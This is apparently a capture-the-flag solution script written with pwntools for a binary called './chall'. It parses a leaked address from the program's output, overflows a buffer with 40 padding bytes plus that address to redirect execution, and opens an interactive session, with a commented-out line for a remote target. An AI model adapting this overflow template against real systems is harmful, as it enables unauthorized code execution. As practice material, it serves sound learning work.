from pwn import *


exe = './chall'
elf = context.binary = ELF(exe)

# remote

io = process(exe)
#io = remote(ip,port)

io.recvuntil(b'with:') # use this to find the string before the "leak"
leak = int(io.recvline().strip().decode(),16)

payload = b'A' * 40

payload += p64(leak) # replace x with the leak you get.


io.sendline(payload) # send  payload


io.interactive()
